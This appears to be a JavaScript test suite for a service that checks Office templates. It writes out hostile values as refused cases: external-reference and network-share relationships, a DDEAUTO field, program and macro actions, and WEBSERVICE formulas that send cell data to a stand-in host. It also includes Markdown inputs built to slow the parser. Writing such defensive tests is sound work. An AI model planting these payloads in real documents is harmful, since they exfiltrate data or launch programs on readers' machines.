"use strict";
// What a template may never bring into the documents made with it, however it is
// written down, and the limits that keep one request or one user from holding up the rest.
const test = require("node:test");
const assert = require("node:assert/strict");
const fs = require("node:fs");
const os = require("node:os");
const path = require("node:path");
const documents = require("./template-fixture");
// The library sits with the admin service locally and on NODE_PATH in the test image.
const adminRequire = (name) => { try { return require(require.resolve(name, { paths: [documents.admin] })); } catch { return require(name); } };
const { unzipSync, zipSync, strFromU8, strToU8 } = adminRequire("fflate");
const presentations = require("./presentation-fixture");
const workbooks = require("./workbook-fixture");
const word = require(documents.admin + "/lib/office-word");
const powerpoint = require(documents.admin + "/lib/office-powerpoint");
const excel = require(documents.admin + "/lib/office-excel");
const { parseMarkdown } = require(documents.admin + "/lib/office-markdown");
const { createOfficeStore, MAX_BYTES_PER_USER, MAX_FILES_PER_USER } = require(documents.admin + "/lib/office-store");

const R = "http://schemas.openxmlformats.org/officeDocument/2006/relationships";
const MASTER_RELS = "ppt/slideMasters/_rels/slideMaster1.xml.rels";
const SHEET_RELS = "xl/worksheets/_rels/sheet1.xml.rels";
const DOCUMENT_RELS = "word/_rels/document.xml.rels";

/** Changes parts of any Office file; `text` reads a part, `set` writes one. */
function rewrite(buffer, change) {
  const files = unzipSync(buffer);
  change((name) => files[name] && strFromU8(files[name]), (name, value) => { files[name] = typeof value === "string" ? strToU8(value) : value; }, files);
  return Buffer.from(zipSync(files));
}
const addRelation = (buffer, part, relation) => rewrite(buffer, (text, set) => set(part, text(part).replace("</Relationships>", `${relation}</Relationships>`)));
const refused = (module, buffer, code, label) => assert.rejects(module.inspectTemplate(buffer), { code }, label);

async function fixtures() {
  return [
    { name: "Word", module: word, buffer: await documents.houseStyleTemplate(), rels: DOCUMENT_RELS },
    { name: "PowerPoint", module: powerpoint, buffer: presentations.houseStylePresentation(), rels: MASTER_RELS },
    { name: "Excel", module: excel, buffer: workbooks.houseStyleWorkbook(), rels: SHEET_RELS },
  ];
}

test("an external reference is refused however the relationship is written", async () => {
  const variants = {
    "single quotes": `<Relationship Id="rIdX" Type="${R}/image" Target="https://extern.example/logo.png" TargetMode='External'/>`,
    "space around the equals sign": `<Relationship Id="rIdX" Type="${R}/image" Target="https://extern.example/logo.png" TargetMode = "External"/>`,
    "other letter case": `<Relationship Id="rIdX" Type="${R}/image" Target="https://extern.example/logo.png" TargetMode="external"/>`,
    "character reference": `<Relationship Id="rIdX" Type="${R}/image" Target="https://extern.example/logo.png" TargetMode="&#69;xternal"/>`,
    "namespace prefix": `<pr:Relationship xmlns:pr="http://schemas.openxmlformats.org/package/2006/relationships" Id="rIdX" Type="${R}/image" Target="https://extern.example/logo.png" TargetMode="External"/>`,
    "target that looks like a hyperlink": `<Relationship Id="rIdX" Type="${R}/image" Target="https://extern.example/hyperlink" TargetMode="External"/>`,
    "absolute address without a target mode": `<Relationship Id="rIdX" Type="${R}/image" Target="https://extern.example/logo.png"/>`,
    "network share without a target mode": `<Relationship Id="rIdX" Type="${R}/image" Target="\\\\bestandsserver.example\\deel\\logo.png"/>`,
    "hyperlink to a file": `<Relationship Id="rIdX" Type="${R}/hyperlink" Target="file://///bestandsserver.example/deel/start.cmd" TargetMode="External"/>`,
  };
  for (const { name, module, buffer, rels } of await fixtures()) {
    for (const [label, relation] of Object.entries(variants)) {
      await refused(module, addRelation(buffer, rels, relation), "TEMPLATE_EXTERNAL_REFERENCE", `${name}: ${label}`);
    }
    // A link a reader can click to a website stays allowed.
    await module.inspectTemplate(addRelation(buffer, rels, `<Relationship Id="rIdX" Type="${R}/hyperlink" Target="https://www.voorbeeldstad.example/" TargetMode="External"/>`));
  }
});

test("macros and embedded objects are recognised by what they are, not by where they are stored", async () => {
  for (const { name, module, buffer, rels } of await fixtures()) {
    const folder = rels.split("/")[0];
    await refused(module, rewrite(addRelation(buffer, rels, `<Relationship Id="rIdX" Type="${R}/oleObject" Target="/${folder}/media/object1.bin"/>`),
      (text, set) => set(`${folder}/media/object1.bin`, new Uint8Array([1, 2, 3]))), "TEMPLATE_EMBEDDED_OBJECT", `${name}: object in another folder`);
    await refused(module, rewrite(addRelation(buffer, rels, `<Relationship Id="rIdX" Type="${R}/image" Target="/${folder}/media/code.bin"/>`), (text, set) => {
      set(`${folder}/media/code.bin`, new Uint8Array([1, 2, 3]));
      set("[Content_Types].xml", text("[Content_Types].xml").replace("</Types>", `<Override PartName="/${folder}/media/code.bin" ContentType="application/vnd.ms-office.vbaProject"/></Types>`));
    }), "TEMPLATE_MACROS", `${name}: macro project under another name`);
    await refused(module, rewrite(addRelation(buffer, rels, `<Relationship Id="rIdX" Type="http://schemas.microsoft.com/office/2006/relationships/vbaProject" Target="/${folder}/media/code.bin"/>`),
      (text, set) => set(`${folder}/media/code.bin`, new Uint8Array([1, 2, 3]))), "TEMPLATE_MACROS", `${name}: macro relationship`);
  }
});

test("a part the checks cannot read with certainty is refused", async () => {
  for (const { name, module, buffer, rels } of await fixtures()) {
    await refused(module, rewrite(buffer, (text, set) => set(rels, Buffer.from("\ufeff" + text(rels), "utf16le"))), "TEMPLATE_INVALID", `${name}: UTF-16`);
    await refused(module, rewrite(buffer, (text, set) => set(rels, text(rels).replace(/^<\?xml[^>]*\?>\s*/, '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY m "External">]>'))), "TEMPLATE_INVALID", `${name}: document type`);
    const twice = rewrite(buffer, (text, set) => set(rels.toUpperCase(), text(rels)));
    // A presentation keeps only the parts its design refers to, so there the extra part simply goes.
    if (module === powerpoint) assert.equal(Object.keys(unzipSync((await module.inspectTemplate(twice)).buffer)).includes(rels.toUpperCase()), false);
    else await refused(module, twice, "TEMPLATE_INVALID", `${name}: same part twice in other case`);
  }
});

test("Word: field codes that fetch from outside or start a program are refused", async () => {
  const template = await documents.houseStyleTemplate();
  const withBody = (xml) => rewrite(template, (text, set) => set("word/document.xml", text("word/document.xml").replace(/(<w:body>)/, `$1${xml}`)));
  const split = (first, second) => `<w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText xml:space="preserve"> ${first}</w:instrText></w:r><w:r><w:instrText>${second}</w:instrText></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>`;
  const cases = {
    "simple field": '<w:p><w:fldSimple w:instr=" INCLUDEPICTURE &quot;https://extern.example/p.png&quot; \\d "/></w:p>',
    "field split over runs": split("INCLUDE", 'TEXT "https://extern.example/tekst.docx" '),
    "character references": "<w:p><w:fldSimple w:instr=' &#68;&#68;&#69;AUTO programma onderwerp '/></w:p>",
    "linked object": split("LINK Excel.Sheet.12 ", '"C:\\\\map\\\\werkmap.xlsx" '),
  };
  for (const [label, xml] of Object.entries(cases)) await refused(word, withBody(xml), "TEMPLATE_EXTERNAL_REFERENCE", label);
  // Ordinary fields stay allowed: page numbers, a date, a table of contents with links inside the document.
  await word.inspectTemplate(withBody(split("PAGE ", "") + split("HYPER", 'LINK \\l "_Toc1" ') + '<w:p><w:fldSimple w:instr=" DATE \\@ &quot;d MMMM yyyy&quot; "/></w:p>'));
});

test("PowerPoint: an action that starts a program or macro is refused", async () => {
  const deck = presentations.houseStylePresentation();
  const master = "ppt/slideMasters/slideMaster1.xml";
  const withAction = (action) => rewrite(deck, (text, set) => set(master, text(master).replace(/<a:rPr\b[^>]*\/>|<p:cNvPr\b([^>]*)\/>/, (tag) => (tag.startsWith("<p:cNvPr")
    ? tag.replace("/>", `><a:hlinkClick r:id="" action="${action}"/></p:cNvPr>`) : tag))));
  assert.match(strFromU8(unzipSync(withAction("ppaction://program"))[master]), /ppaction:\/\/program/);
  await refused(powerpoint, withAction("ppaction://program"), "TEMPLATE_EMBEDDED_OBJECT", "program");
  await refused(powerpoint, withAction("ppaction://macro?name=Start"), "TEMPLATE_EMBEDDED_OBJECT", "macro");
  await refused(powerpoint, withAction("ppaction&#58;//program"), "TEMPLATE_EMBEDDED_OBJECT", "character reference");
  await powerpoint.inspectTemplate(withAction("ppaction://hlinkshowjump?jump=nextslide"));
});

test("Excel: a template formula may calculate, but not reach outside the workbook", async () => {
  const workbook = workbooks.houseStyleWorkbook();
  const sheet = "xl/worksheets/sheet1.xml";
  const withFormula = (formula) => rewrite(workbook, (text, set) => set(sheet, text(sheet).replace("</sheetData>", `<row r="50"><c r="A50"><f>${formula}</f></c></row></sheetData>`)));
  for (const formula of ['WEBSERVICE("https://extern.example/?"&amp;A1)', '_xlfn.WEBSERVICE("https://extern.example/")', 'IF(A1=1,_xlfn.IMAGE("https://extern.example/p.png"),0)',
    "programma|'onderwerp'!A0", "[1]Blad1!A1", "'C:\\map\\[ander.xlsx]Blad1'!A1", 'RTD("server.prog",,"x")', "&#87;EBSERVICE(A1)", 'CALL("bibliotheek","functie","J")']) {
    await refused(excel, withFormula(formula), "TEMPLATE_EXTERNAL_REFERENCE", formula);
  }
  await refused(excel, rewrite(workbook, (text, set) => set("xl/workbook.xml", text("xl/workbook.xml").replace("</sheets>", '</sheets><definedNames><definedName name="Koers">WEBSERVICE("https://extern.example/")</definedName></definedNames>'))),
    "TEMPLATE_EXTERNAL_REFERENCE", "defined name");
  // What an organisation normally uses stays allowed, also when the text mentions a function or an address.
  for (const formula of ["SUM(A1:A9)", "VLOOKUP(A1,Blad2!A:B,2,FALSE)", 'IF(A1="","Zie https://www.voorbeeldstad.example/ of WEBSERVICE(",TODAY())', "Tabel1[[#This Row],[bedrag excl. btw]]*1.21", 'HYPERLINK("https://www.voorbeeldstad.example/","Website")']) {
    await excel.inspectTemplate(withFormula(formula.replaceAll("&", "&amp;").replaceAll('"', "&quot;")));
  }
});

test("Excel and PowerPoint: a field is only filled in text, so a value never becomes a formula or markup", async () => {
  const sheet = "xl/worksheets/sheet1.xml";
  const value = '"&SUM(A1:A9)&"';
  const workbook = rewrite(workbooks.houseStyleWorkbook(), (text, set) => set(sheet, text(sheet).replace("</sheetData>",
    '<row r="50"><c r="A50" t="str"><f>"Afdeling: {{afdeling}}"</f></c><c r="B50" t="inlineStr"><is><t>Afdeling: {{afdeling}}</t></is></c></row></sheetData>')));
  const inspected = await excel.inspectTemplate(workbook);
  assert.deepEqual(inspected.fields, ["afdeling"]);
  const made = unzipSync(await excel.renderTemplate({ template: inspected, title: "Titel", markdown: "| a |\n|---|\n| 1 |", fields: { afdeling: value } }));
  const result = strFromU8(made[sheet]);
  assert.ok(result.includes('<f>"Afdeling: {{afdeling}}"</f>'), "the formula is left as the organisation wrote it");
  assert.ok(result.includes("<t>Afdeling: &quot;&amp;SUM(A1:A9)&amp;&quot;</t>"), "the text cell holds the value as text");

  const master = "ppt/slideMasters/slideMaster1.xml";
  const deck = rewrite(presentations.houseStylePresentation(), (text, set) => set(master, text(master).replace(/<p:cNvPr id="(\d+)" name="[^"]*"/, '<p:cNvPr id="$1" name="{{afdeling}}"')));
  const design = await powerpoint.inspectTemplate(deck);
  const slides = unzipSync(await powerpoint.renderTemplate({ template: design, title: "Titel", markdown: "## Dia\n- punt", fields: { afdeling: "Ruimte" } }));
  assert.ok(strFromU8(slides[master]).includes('name="{{afdeling}}"'), "an attribute is not filled");
});

test("reading Markdown takes time in step with its length, also for the longest input", () => {
  const length = 200000;
  const inputs = {
    "opening brackets": "[".repeat(length),
    "closing marks of a heading": `# x${"#".repeat(length)}x`,
    "spaces in a heading": `# x${" ".repeat(length)}x`,
    "unfinished links": "[a](b".repeat(length / 5),
    "unfinished labels": "[a".repeat(length / 2),
    "unfinished bold": "**a".repeat(length / 4),
    "unfinished code": "`a".repeat(length / 2),
    "table of bars": `|a\n|--\n${"|".repeat(length)}`,
    "spaces after a list mark": `1.${" ".repeat(length)}x`,
  };
  for (const [label, markdown] of Object.entries(inputs)) {
    const started = process.hrtime.bigint();
    try { parseMarkdown(markdown); } catch (error) { assert.ok(error instanceof RangeError, label); }
    const milliseconds = Number(process.hrtime.bigint() - started) / 1e6;
    // Before the fix the first two took more than ten seconds; the margin is for a slow CI machine.
    assert.ok(milliseconds < 2500, `${label}: ${Math.round(milliseconds)} ms`);
  }
  assert.deepEqual(parseMarkdown("## Kop ##")[0].inlines, [{ text: "Kop" }]);
  assert.deepEqual(parseMarkdown("Zie [de nota](https://example.org/nota).")[0].inlines[1], { text: "de nota", link: "https://example.org/nota" });
});

test("a user's files stay within a number and a total size; the oldest go first", (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "govchat-office-quota-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  let clock = Date.parse("2027-01-04T09:00:00Z");
  const store = createOfficeStore({ dataDir: path.join(root, "data"), publishDir: path.join(root, "publish"), env: {}, now: () => clock });
  const user = "64a1b2c3d4e5f60718293a4b";
  const other = "64a1b2c3d4e5f60718293a4c";
  const big = Buffer.alloc(Math.floor(MAX_BYTES_PER_USER / 3) + 1);
  const save = (owner, buffer) => { clock += 1000; return store.saveFile(owner, { type: "word", filename: "nota.docx", buffer, preview: "<p>voorbeeld</p>" }); };
  const kept = save(other, Buffer.from("van een ander"));
  const first = save(user, big);
  const second = save(user, big);
  assert.ok(store.readFile(user, first.id) && store.readFile(user, second.id));
  const third = save(user, big);
  assert.equal(store.readFile(user, first.id), null, "the oldest file made room");
  assert.ok(store.readFile(user, second.id) && store.readFile(user, third.id) && store.readFile(other, kept.id));
  assert.ok(MAX_FILES_PER_USER > 3);
});
